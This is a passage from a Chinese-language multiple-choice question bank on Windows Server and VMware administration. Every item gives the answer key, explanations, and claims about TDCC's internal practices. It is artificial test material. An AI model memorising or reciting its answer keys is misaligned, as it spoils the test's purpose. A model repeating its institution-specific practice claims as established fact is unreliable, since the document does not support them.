        ]
      }
    },
    {
      "id": 159,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "VMware 核心診斷 (PSOD)",
      "stem": "當 VMware ESXi 實體主機發生嚴重核心崩潰（Kernel Panic）時，螢幕通常會顯示紫底白字的紫屏畫面（PSOD, Purple Screen of Death）。管理員在排查 PSOD 時，最關鍵且標準的處理步驟為何？",
      "options": [
        {
          "label": "A",
          "text": "拍攝並記錄 PSOD 畫面上的核心回溯追蹤（Backtrace）、故障 CPU 核心編號與引發異常的模組名稱，並重啟主機收集 ESXi 核心傾印檔 (Core Dump) 供原廠分析"
        },
        {
          "label": "B",
          "text": "立即更換整座機房所有網路線"
        },
        {
          "label": "C",
          "text": "刪除所有 Active Directory 網域控制站"
        },
        {
          "label": "D",
          "text": "將伺服器直接棄置至廢棄物處理場"
        }
      ],
      "answer": "A",
      "analysis": "PSOD 畫面包含核心崩潰瞬間的寄存器狀態、程式計數器與驅動模組。配合透過 ESXi 網路核心傾印 (Netdump) 自動回傳的 Dump 檔案，是原廠定位硬體記憶體故障或特定驅動瑕疵的唯一依據。",
      "detailedExplanation": {
        "keyConcept": "ESXi PSOD 故障分析與 Core Dump 收集",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "遇到 PSOD 切勿盲目冷重啟而不保留畫面，拍照或遠端 iLO/iDRAC 截圖是維運首要 SOP。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，記錄 Backtrace 與擷取 Dump 檔案。(B)(C)(D) 荒謬且無法解決根本問題。"
          },
          {
            "title": "集保實務連結",
            "content": "集保之硬體監控系統自動對伺服器主機板進行巡檢，並落實 PSOD 故障記錄通報標準程序。"
          }
        ]
      }
    },
    {
      "id": 160,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "VMware 儲存技術 (Multipathing)",
      "stem": "在 ESXi 透過光纖通道（Fibre Channel, FC）或 iSCSI 連接企業儲存陣列時，VMware 內建的多重路徑外掛程式（NMP）中，下列哪一種原生路徑選擇原則（PSP）最常用於將 I/O 請求動態循環分流至所有可用的活動路徑？",
      "options": [
        {
          "label": "A",
          "text": "循環配置資源 (Round Robin, VMW_PSP_RR)"
        },
        {
          "label": "B",
          "text": "最近使用 (Most Recently Used, VMW_PSP_MRU)"
        },
        {
          "label": "C",
          "text": "固定路徑 (Fixed, VMW_PSP_FIXED)"
        },
        {
          "label": "D",
          "text": "隨機丟棄 (Random Drop)"
        }
      ],
      "answer": "A",
      "analysis": "Round Robin (RR) 演算法會在所有可用的 Active/Optimized 實體儲存路徑之間依據 I/O 次數（預設每 1000 個 I/O，可調校為 1 個 I/O）輪替分發請求，實現最大儲存吞吐量與硬體容錯。",
      "detailedExplanation": {
        "keyConcept": "ESXi 儲存多重路徑原則 (PSP) 比較",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "MRU 專用於 Active/Passive 舊式儲存，Fixed 僅綁定單一路徑，現代企業 SAN 儲存普遍強烈建議將 PSP 配置為 Round Robin。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，Round Robin 具備多路徑分流效能優勢。(B) 僅故障轉移不分流。(C) 偏重單一路徑。(D) 荒謬。"
          },
          {
            "title": "集保實務連結",
            "content": "集保所有 ESXi 主機對核心儲存 LUN 一律將多重路徑設定為 Round Robin 並優化切換閥值。"
          }
        ]
      }
    },
    {
      "id": 161,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows Server (AD CS PKI)",
      "stem": "企業內部部署 Active Directory 憑證服務（AD CS）建立內部公鑰基礎設施（PKI）時，國際資安最佳實踐強烈建議對於「根憑證授權單位（Root CA）」採取何種部署架構？",
      "options": [
        {
          "label": "A",
          "text": "建置為「離線獨立式根 CA (Offline Standalone Root CA)」，在核發從屬發證 CA (Subordinate Issuing CA) 的憑證後即將該主機斷網關機並封存於安全保險庫中"
        },
        {
          "label": "B",
          "text": "建置在所有員工都可以隨意連線的公開網頁伺服器上"
        },
        {
          "label": "C",
          "text": "直接將 Root CA 私鑰明文張貼在公司公告欄"
        },
        {
          "label": "D",
          "text": "絕對不建置任何 Root CA，僅信任不受控的外部黑客網站憑證"
        }
      ],
      "answer": "A",
      "analysis": "根 CA (Root CA) 的私鑰是全企業所有數位憑證信任鏈的源頭。一旦 Root CA 遭滲透篡改，全公司所有身分信任體系全面崩潰；離線保護是極限防護的唯一手段。",
      "detailedExplanation": {
        "keyConcept": "企業雙層 PKI 架構與離線根 CA (Offline Root CA)",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "日常的端點、伺服器與使用者憑證核發一律由在線的從屬發證 CA (Issuing CA) 負責，Root CA 僅每隔數年開機一次簽發新的 CRL 或子 CA 憑證。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，離線獨立 Root CA 是標準國防與金融安全架構。(B)(C)(D) 均屬重大資安毀滅行為。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所內部企業 PKI 架構嚴格遵從雙層離線根 CA 規範，物理隔離保障根金鑰絕對安全。"
          }
        ]
      }
    },
    {
      "id": 162,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows Server (憑證撤銷驗證)",
      "stem": "在微軟 PKI 架構中，相較於傳統定期發布的憑證撤銷清單（CRL，檔案龐大且有更新時間延遲），提供「輕量化、即時查詢特定單張憑證是否已被吊銷」的快速在線通訊協定為？",
      "options": [
        {
          "label": "A",
          "text": "在線憑證狀態通訊協定 (OCSP, Online Certificate Status Protocol)"
        },
        {
          "label": "B",
          "text": "檔案傳輸通訊協定 (FTP)"
        },
        {
          "label": "C",
          "text": "簡易郵件傳輸通訊協定 (SMTP)"
        },
        {
          "label": "D",
          "text": "網路新聞傳輸通訊協定 (NNTP)"
        }
      ],
      "answer": "A",
      "analysis": "OCSP 允許用戶端僅需發送特定憑證序號的查詢請求，OCSP 回應程式 (Responder) 即刻返回「Good / Revoked / Unknown」簡短簽名狀態，大幅減輕網路負擔並提升即時性。",
      "detailedExplanation": {
        "keyConcept": "OCSP 即時憑證狀態檢查機制",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "在金融高頻交易或 802.1X 網路認證中，OCSP 避免了端點每次都要下載數十 MB 完整 CRL 清單的延遲問題。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，OCSP 即時憑證驗證協定。(B)(C)(D) 與憑證狀態查詢無關。"
          },
          {
            "title": "集保實務連結",
            "content": "集保內部部署高可用 OCSP 陣列，為 OA 端點與內部 Web 服務提供毫秒級憑證有效性校驗。"
          }
        ]
      }
    },
    {
      "id": 163,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows Server (網路原則伺服器 NPS)",
      "stem": "Windows Server 內建的「網路原則伺服器 (Network Policy Server, NPS)」在企業資安架構中，主要充當下列何種標準網路認證協定的伺服器角色？",
      "options": [
        {
          "label": "A",
          "text": "RADIUS (Remote Authentication Dial-In User Service) 伺服器"
        },
        {
          "label": "B",
          "text": "DNS 根伺服器"
        },
        {
          "label": "C",
          "text": "BitTorrent 種子伺服器"
        },
        {
          "label": "D",
          "text": "串流廣播電台伺服器"
        }
      ],
      "answer": "A",
      "analysis": "Windows NPS 是微軟原生的 RADIUS 伺服器，負責介接企業無線 AP (Wi-Fi 802.1X)、有線網路交換器、VPN 與遠端桌面閘道，向 Active Directory 集中驗證同仁身分並下發存取原則。",
      "detailedExplanation": {
        "keyConcept": "Windows NPS (RADIUS) 集中存取控制",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "透過 NPS 結合健康原則 (Health Policies)，能強制只有通過 AD 驗證且具備合法電腦憑證的 OA 設備方能接入辦公網絡。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，NPS 即微軟 RADIUS 伺服器。(B)(C)(D) 職能不符。"
          },
          {
            "title": "集保實務連結",
            "content": "集保全體辦公大樓之 802.1X 有線網路與企業 Wi-Fi 認證均由 Windows NPS 叢集集中身分驗證。"
          }
        ]
      }
    },
    {
      "id": 164,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows 防火牆 (WFAS)",
      "stem": "Windows Server 與 Windows 10/11 內建的「具有進階安全性的 Windows 防火牆 (WFAS)」，相較於一般傳統簡易防火牆，其最突出的進階安全特色為何？",
      "options": [
        {
          "label": "A",
          "text": "原生深度整合 IPsec 加密通訊協定，能設定「連線安全規則 (Connection Security Rules)」，依據 Active Directory 網域電腦或使用者身分進行 Kerberos 雙向鑑別，並強制傳輸加密"
        },
        {
          "label": "B",
          "text": "完全無法阻擋任何網路封包"
        },
        {
          "label": "C",
          "text": "只能在未安裝任何網卡的電腦上啟用"
        },
        {
          "label": "D",
          "text": "每次開機都會自動將防火牆原則全數刪除"
        }
      ],
      "answer": "A",
      "analysis": "WFAS 不僅是傳統的 Port/IP 篩選器，更能結合 IPsec 與 AD 實現「網域隔離 (Domain Isolation)」與「伺服器隔離 (Server Isolation)」，未經驗證信任的外部主機連封包都無法建立。",
      "detailedExplanation": {
        "keyConcept": "具有進階安全性的 Windows 防火牆 (WFAS) 與 IPsec 整合",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "管理員可透過 GPO 集中推播 WFAS 原則，強制伺服器間（如 Web 到 Database）傳輸必須使用 IPsec AES 傳輸加密。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，整合 IPsec、身分鑑別與傳輸加密。(B)(C)(D) 荒謬。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在內部重要伺服器網段配置 WFAS 連線安全規則，打造端到端的傳輸防監聽保護。"
          }
        ]
      }
    },
    {
      "id": 165,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows 遠端存取 (Always On VPN)",
      "stem": "微軟推薦用以取代過時的 DirectAccess，為企業外勤筆電提供安全無感、自動連回公司內網的現代企業遠端存取解決方案為？",
      "options": [
        {
          "label": "A",
          "text": "Always On VPN"
        },
        {
          "label": "B",
          "text": "PPTP (Point-to-Point Tunneling Protocol)"
        },
        {
          "label": "C",
          "text": "遠端桌面 Web 連線 2000 年版"
        },
        {
          "label": "D",
          "text": "開放所有內網 IP 給網際網路直接連線"
        }
      ],
      "answer": "A",
      "analysis": "Always On VPN 支援裝置通道 (Device Tunnel，開機未登入前即連通以利派送 GPO) 與使用者通道 (User Tunnel)，結合 IKEv2、條件式存取與 TPM 設備鑑別，安全強度大幅超越傳統手動撥號 VPN。",
      "detailedExplanation": {
        "keyConcept": "微軟 Always On VPN 架構與資安優勢",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "淘汰了易受破解的 PPTP，全面採用 IKEv2 加密通道，並與 Intune/Azure MFA 完美聯邦整合。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，現代安全企業 VPN。(B) 過時且具已知漏洞之協定。(C)(D) 嚴重資安隱患。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在因應主管差旅或疫情遠距辦公時，採用 Always On VPN 搭配嚴格設備憑證鑑別。"
          }
        ]
      }
    },
    {
      "id": 166,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows 啟動安全 (BitLocker Network Unlock)",
      "stem": "在微軟企業環境中，部署在實體機房內的 Windows 伺服器若啟用了 BitLocker，為避免每次伺服器重新開機時都需要管理員親赴機房手動輸入解密 PIN 碼，可啟用哪一項安全技術？",
      "options": [
        {
          "label": "A",
          "text": "BitLocker 網路解除鎖定 (BitLocker Network Unlock)"
        },
        {
          "label": "B",
          "text": "直接停用 BitLocker"
        },
        {
          "label": "C",
          "text": "將 PIN 碼刻在伺服器外殼上"
        },
        {
          "label": "D",
          "text": "永久禁止伺服器重新開機"
        }
      ],
      "answer": "A",
      "analysis": "Network Unlock 要求伺服器具備 TPM 且必須連接至企業內部信任的受保護乙太網路上。開機時透過 UEFI 向內部 WDS/DHCP 發送金鑰請求，經證書確認在內網後自動解鎖，一旦主機被拔離機房失竊則強制鎖死要求手動金鑰！",
      "detailedExplanation": {
        "keyConcept": "BitLocker 網路解除鎖定 (Network Unlock) 原理",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "完美兼顧了「機房無人值守自動重啟」與「防止實體主機遭竊取走資料」的雙重安全考量。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，基於信任網路的自動解鎖機制。(B)(C)(D) 喪失加密保護或荒謬。"
          },
          {
            "title": "集保實務連結",
            "content": "集保機房之專屬 Windows 實體主機評估導入 Network Unlock，兼顧夜間補丁重開效率與硬體防竊。"
          }
        ]
      }
    },
    {
      "id": 167,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows DNS 安全 (DNSSEC)",
      "stem": "DNS 安全性擴充模組（DNSSEC）在 Windows Server DNS 伺服器上的核心防護作用為下列何者？",
      "options": [
        {
          "label": "A",
          "text": "透過非對稱密碼學對 DNS 區域資料進行數位簽章，確保用戶端收到的 DNS 解析結果具備「來源可信度 (Origin Authentication)」與「資料完整性 (Data Integrity)」，有效防範 DNS 快取毒化與偽造"
        },
        {
          "label": "B",
          "text": "將所有網址自動翻譯成古代拉丁文"
        },
        {
          "label": "C",
          "text": "徹底封鎖所有網站的造訪"
        },
        {
          "label": "D",
          "text": "將網路頻寬提升 100 倍"
        }
      ],
      "answer": "A",
      "analysis": "DNSSEC 解決了傳統 DNS 明文查詢易遭中間人篡改或快取污染（DNS Cache Poisoning）的致命缺陷，透過信任鏈 (Trust Chain) 驗證 RRSIG 數位簽名。",
      "detailedExplanation": {
        "keyConcept": "DNSSEC (DNS Security Extensions) 運作機制",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "在金融關鍵域名解析上，啟用 DNSSEC 能徹底杜絕攻擊者將集保官方網址偽造解析到釣魚伺服器的風險。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，數位簽章驗證真實性與完整性。(B)(C)(D) 與 DNSSEC 技術本質無關。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所核心對外服務網域均已完成 DNSSEC 簽章配置，捍衛金融連線權威性。"
          }
        ]
      }
    },
    {
      "id": 168,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows 基礎網路防禦",
      "stem": "在區域網路交換器中，為防範攻擊者私自架設未授權的流氓 DHCP 伺服器或發動 DHCP 耗盡攻擊（DHCP Starvation），網路工程師應在交換器上啟用的關鍵二層安全防護技術為？",
      "options": [
        {
          "label": "A",
          "text": "DHCP 窺探 (DHCP Snooping)"
        },
        {
          "label": "B",
          "text": "關閉交換器電源開關"
        },
        {
          "label": "C",
          "text": "全面取消所有密碼"
        },
        {
          "label": "D",
          "text": "將所有電腦連接至同一個集線器 (Hub)"
        }
      ],
      "answer": "A",
      "analysis": "DHCP Snooping 將交換器通訊埠劃分為「信任埠 (Trusted Ports，僅連接合法 DHCP 伺服器)」與「非信任埠 (Untrusted Ports，一般用戶端)」，所有從非信任埠流入的 DHCP 回覆封包 (DHCPOFFER, DHCPACK) 一律直接丟棄！",
      "detailedExplanation": {
        "keyConcept": "DHCP Snooping 區域網路二層防護技術",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "DHCP Snooping 還會動態維護一張 DHCP 繫結資料庫，進一步支援動態 ARP 檢查 (DAI) 與 IP 來源防護 (IPSG)。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，DHCP 窺探。(B)(C)(D) 均不符合網管實務。"
          },
          {
            "title": "集保實務連結",
            "content": "集保各辦公大樓之存取層 (Access Layer) 交換器全數啟用 DHCP Snooping，杜絕內網偽冒 DHCP 攻擊。"
          }
        ]
      }
    },
    {
      "id": 169,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows 核心時間同步 (w32tm)",
      "stem": "在 Windows Active Directory 網域中，管理網域控制站與端點時間同步服務的核心命令列診斷工具為？",
      "options": [
        {
          "label": "A",
          "text": "w32tm.exe (Windows Time 工具，如 w32tm /resync 或 w32tm /query /status)"
        },
        {
          "label": "B",
          "text": "notepad.exe"
        },
        {
          "label": "C",
          "text": "calc.exe"
        },
        {
          "label": "D",
          "text": "mspaint.exe"
        }
      ],
      "answer": "A",
      "analysis": "`w32tm` 是 Windows 系統時間服務的原生指令列工具，能即時查詢時間來源（Source）、校時層次（Stratum）、時鐘偏差並強制觸發立即與 NTP 伺服器同步。",
      "detailedExplanation": {
        "keyConcept": "w32tm 時間校準命令列實務",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "在排查 Kerberos 票據異常（Event ID 4625 提示 Clock skew）時，執行 `w32tm /query /status` 與 `w32tm /resync` 是維運標準招式。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，Windows Time 診斷專用指令。(B)(C)(D) 文書工具。"
          },
          {
            "title": "集保實務連結",
            "content": "集保維運清冊中將 `w32tm /query /peers` 列為網域巡檢的標準確認項目。"
          }
        ]
      }
    },
    {
      "id": 170,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows 叢集技術 (WSFC Quorum)",
      "stem": "在 Windows Server 容錯移轉叢集（WSFC，常用於 SQL Server AlwaysOn 或 Hyper-V 叢集）中，「仲裁（Quorum）」與「見證（Witness，如磁碟見證、檔案共用見證或雲端見證）」的核心機制用途為何？",
      "options": [
        {
          "label": "A",
          "text": "在叢集節點發生網路分割或部分節點故障時，確保僅有獲得「過半數投票權（Majority Vote）」的一方繼續提供服務，徹底防止「大腦分裂 (Split-Brain)」導致資料毀損"
        },
        {
          "label": "B",
          "text": "讓所有伺服器同時格式化硬碟"
        },
        {
          "label": "C",
          "text": "自動在螢幕上播放古典音樂"
        },
        {
          "label": "D",
          "text": "隨機隨機挑選一台伺服器關機以測試手氣"
        }
      ],
      "answer": "A",
      "analysis": "Split-Brain 指網路中斷時，兩組各自隔離的節點均誤以為對方死機，同時嘗試接管並寫入同一份儲存資料庫，導致嚴重資料覆寫災難；仲裁機制強制以法定多數決杜絕此問題。",
      "detailedExplanation": {
        "keyConcept": "WSFC 叢集仲裁機制與防範大腦分裂",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "偶數節點叢集通常必須配置 Witness（如 Cloud Witness 儲存於 Azure Storage Blob），形成奇數票以達成嚴格過半。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，防止 Split-Brain 雙頭決策與資料破壞。(B)(C)(D) 荒謬。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在重要 Windows 應用叢集中配置仲裁見證，確保災難切換時資料一致性絕對可靠。"
          }
        ]
      }
    },
    {
      "id": 171,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "系統效能監控 (PerfMon)",
      "stem": "在 Windows Server 效能監視器 (Performance Monitor) 中，若欲判斷實體伺服器是否面臨嚴重的實體記憶體不足導致系統頻繁將資料分頁換出至硬碟，最關鍵的效能計數器 (Counter) 為？",
      "options": [
        {
          "label": "A",
          "text": "Memory\\Pages/sec (每秒分頁數) 與 Memory\\Available MBytes (可用記憶體 MB 數)"
        },
        {
          "label": "B",
          "text": "Print Queue\\Total Jobs Printed"
        },
        {
          "label": "C",
          "text": "Browser\\Announcements Server/sec"
        },
        {
          "label": "D",
          "text": "Battery\\Charge Level"
        }
      ],
      "answer": "A",
      "analysis": "`Pages/sec` 反映記憶體分頁錯誤（Hard Page Faults）迫使系統向磁碟換入換出的頻率，若此值持續維持高檔且 `Available MBytes` 枯竭，代表實體 RAM 已不堪重負。",
      "detailedExplanation": {
        "keyConcept": "Windows 效能計數器關鍵指標分析",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "結合 `Paging File\\% Usage` 觀察虛擬記憶體使用率，工程師可明確向主管提出增加實體記憶體之硬體擴充建議。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，記憶體瓶頸的核心監控指標。(B) 列印工作數。(C) 舊式瀏覽。(D) 電池電量。"
          },
          {
            "title": "集保實務連結",
            "content": "集保維運團隊在生產環境設定 PerfMon 警報收集器，當記憶體與磁碟隊列超標時自動發布告警。"
          }
        ]
      }
    },
    {
      "id": 172,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "系統效能監控 (磁碟隊列)",
      "stem": "評估 Windows 伺服器儲存子系統（磁碟 I/O）是否存在嚴重效能瓶頸時，若「LogicalDisk\\Avg. Disk Queue Length（平均磁碟佇列長度）」長期超過特定數值，即代表磁碟讀寫已發生塞車延遲？",
      "options": [
        {
          "label": "A",
          "text": "長期超過實體主軸（磁碟軸數或通道數）的 2 倍以上"
        },
        {
          "label": "B",
          "text": "等於 0"
        },
        {
          "label": "C",
          "text": "大於負數"
        },
        {
          "label": "D",
          "text": "小於 0.001"
        }
      ],
      "answer": "A",
      "analysis": "磁碟佇列長度代表排隊等待處理的 I/O 請求數。經驗法則：單一磁碟的主軸若長度持續大於 2（或磁碟回應時間 Avg. Disk sec/Transfer > 25ms），表示磁碟 I/O 已嚴重制約系統效能。",
      "detailedExplanation": {
        "keyConcept": "磁碟 I/O 效能瓶頸研判基準",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "此時應進一步排查是否有勒索軟體在大量加密磁碟，或是特定資料庫索引遺失引發的全表大量掃描。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，超過主軸數的 2 倍即為延遲瓶頸。(B)(C)(D) 均不符合判斷標準。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在日常系統巡檢中對核心交易磁碟佇列長度與讀寫延遲實施毫秒級監控。"
          }
        ]
      }
    },
    {
      "id": 173,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "系統備份 (System State)",
      "stem": "使用 Windows Server Backup 對網域控制站 (DC) 進行備份時，必須勾選下列哪一項核心項目，才能在災難時完整還原 Active Directory 目錄資料庫 (NTDS.dit)、SYSVOL 與系統註冊表？",
      "options": [
        {
          "label": "A",
          "text": "系統狀態備份 (System State Backup)"
        },
        {
          "label": "B",
          "text": "我的音樂資料夾"
        },
        {
          "label": "C",
          "text": "小畫家圖片暫存"
        },
        {
          "label": "D",
          "text": "資源回收筒捷徑"
        }
      ],
      "answer": "A",
      "analysis": "System State 專門打包 AD 核心資料庫 (ntds.dit)、登錄檔 (Registry)、COM+ 類別註冊資料庫、系統開機檔案與 SYSVOL，是網域控制站災難復原的唯一合法備份基準。",
      "detailedExplanation": {
        "keyConcept": "Windows Server 系統狀態備份 (System State)",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "未備份 System State 的 DC 一旦磁碟全毀，將無法透過簡單的檔案複製還原 Active Directory 樹狀結構。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，包含 AD 核心資料庫與註冊表。(B)(C)(D) 與系統目錄服務備份無關。"
          },
          {
            "title": "集保實務連結",
            "content": "集保每日排程自動將各網域控制站之 System State 備份並傳輸至離線異地儲存保存。"
          }
        ]
      }
    },
    {
      "id": 174,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "藍屏故障排除 (BSOD)",
      "stem": "當 Windows 伺服器發生藍屏當機重開後，維運人員最常使用微軟官方的哪一款強大除錯工具來開啟並分析 `C:\\Windows\\MEMORY.DMP` 傾印檔案，以精確定位造成當機的驅動程式 (.sys)？",
      "options": [
        {
          "label": "A",
          "text": "WinDbg (Windows Debugger，搭配 !analyze -v 命令)"
        },
        {
          "label": "B",
          "text": "Microsoft Excel"
        },
        {
          "label": "C",
          "text": "PowerPoint 簡報播放器"
        },
        {
          "label": "D",
          "text": "WordPad 寫字板"
        }
      ],
      "answer": "A",
      "analysis": "WinDbg 配合微軟公開符號伺服器 (Microsoft Public Symbol Server)，下達 `!analyze -v` 指令可在數秒內自動解析出崩潰的 Bugcheck 代碼與元兇模組（IMAGE_NAME）。",
      "detailedExplanation": {
        "keyConcept": "WinDbg 藍屏記憶體傾印 (Memory Dump) 實戰",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "例如排查出是某張第三方老舊網卡驅動引發 DRIVER_IRQL_NOT_LESS_OR_EQUAL，即可精準升級該驅動徹底解決系統不穩定問題。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，WinDbg 是微軟官方除錯核心工具。(B)(C)(D) 文書工具無法解析二進位 Dump。"
          },
          {
            "title": "集保實務連結",
            "content": "集保系統工程師具備 WinDbg 初階分析能力，能在發生異常當機時迅速向硬體原廠提供故障模組鑑定。"
          }
        ]
      }
    },
    {
      "id": 175,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "事件集中轉發 (WEF)",
      "stem": "微軟內建的「Windows 事件轉發 (Windows Event Forwarding, WEF)」架構，允許數百台 OA 用戶端將其安全性事件自動推送至集中收集伺服器，其底層通訊主要基於何種協定？",
      "options": [
        {
          "label": "A",
          "text": "WinRM / WS-Management 協定（使用 HTTP 5985 或 HTTPS 5986 傳輸）"
        },
        {
          "label": "B",
          "text": "未加密的 Telnet"
        },
        {
          "label": "C",
          "text": "郵件 POP3 協定"
        },
        {
          "label": "D",
          "text": "超音波頻段傳輸"
        }
      ],
      "answer": "A",
      "analysis": "WEF 採用原生 WinRM 推送機制，無需在每台端點安裝第三方肥大的 Agent，且原生支援 Kerberos 雙向身分驗證與傳輸加密，輕量高效。",
      "detailedExplanation": {
        "keyConcept": "Windows Event Forwarding (WEF) 原生集中日誌架構",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "WEF 支援訂閱 (Subscriptions) 與 XPath 篩選器，僅抽取特定高危 Event ID（如 4624, 4688, 4104）回傳，節省大量頻寬。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，WinRM / WS-Management 協定。(B)(C)(D) 與系統日誌轉發架構不符。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在部分特定封閉網段利用 WEF 機制集中收集稽核日誌後，再轉送至 SIEM 大數據平台。"
          }
        ]
      }
    },
    {
      "id": 176,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "檔案分散式架構 (DFS)",
      "stem": "在跨多個辦公據點的企業環境中，部署微軟「分散式檔案系統 (Distributed File System, DFS)」，其中「DFS 命名空間 (DFS Namespaces)」的主要功能為？",
      "options": [
        {
          "label": "A",
          "text": "將散落於全公司不同實體檔案伺服器上的共用資料夾，整合虛擬化為單一統一的邏輯階層樹狀路徑（如 \\\\company.com\\Shared）供同仁便捷存取"
        },
        {
          "label": "B",
          "text": "將所有員工的名字改為英文代號"
        },
        {
          "label": "C",
          "text": "強制所有檔案壓縮為 ZIP 格式"
        },
        {
          "label": "D",
          "text": "禁止所有員工儲存檔案"
        }
      ],
      "answer": "A",
      "analysis": "DFS Namespaces 消除使用者必須死背各台主機 IP 或實體伺服器名稱（如 \\\\Server1\\data, \\\\Server2\\finance）的痛苦，提供一致且具備後台容錯透明轉向的統一命名空間。",
      "detailedExplanation": {
        "keyConcept": "DFS Namespaces 與 DFS Replication 雙軌架構",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "結合 DFS-R (複寫)，當某處機房檔案主機故障時，命名空間可自動引導同仁切換存取另一處機房的複本資料夾，實現高可用性。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，統一邏輯路徑虛擬化。(B)(C)(D) 與分散式檔案系統無關。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在各辦公室之間建立 DFS 命名空間，提供跨據點標準化、透明且具備容錯之公務檔案共享服務。"
          }
        ]
      }
    },
    {
      "id": 177,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "磁碟還原技術 (VSS Writers)",
      "stem": "在 Windows 系統中，備份軟體在發動資料庫（如 SQL Server 或 Active Directory）熱備份時，依託「磁碟陰影複製服務 (VSS)」與資料庫專屬的哪一項元件通訊，以確保記憶體暫存數據完整落盤並達到「應用程式一致性（Application-Consistent）」？",
      "options": [
        {
          "label": "A",
          "text": "VSS 寫入器 (VSS Writers，如 SqlServerWriter, NTDS Writer)"
        },
        {
          "label": "B",
          "text": "電腦喇叭控制軟體"
        },
        {
          "label": "C",
          "text": "桌布切換程式"
        },
        {
          "label": "D",
          "text": "鍵盤指示燈"
        }
      ],
      "answer": "A",
      "analysis": "VSS 架構包含三者：VSS Requester (備份軟體)、VSS Provider (建立快照的儲存/作業系統底層) 與 VSS Writer (應用程式端)。VSS Writer 負責在快照生成瞬間凍結 I/O 並將 Dirty Cache 刷入磁碟。",
      "detailedExplanation": {
        "keyConcept": "磁碟陰影複製服務 (VSS) 架構元件運作原理",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "若執行 `vssadmin list writers` 發現某個 Writer 處於 Failed 狀態，該資料庫的備份將僅為崩潰一致性 (Crash-Consistent)，可能面臨資料遺失風險。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，VSS Writers 協調應用程式快照一致性。(B)(C)(D) 無關。"
          },
          {
            "title": "集保實務連結",
            "content": "集保排程備份腳本均會預檢 NTDS 與 SQL VSS Writers 狀態，確保金融結算資料庫具備百分之百還原可靠性。"
          }
        ]
      }
    },
    {
      "id": 178,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "磁碟儲存階層 (Storage Tiering)",
      "stem": "Windows Server 儲存空間（Storage Spaces）支援「階層式儲存（Storage Tiering）」，其主要運作邏輯為何？",
      "options": [
        {
          "label": "A",
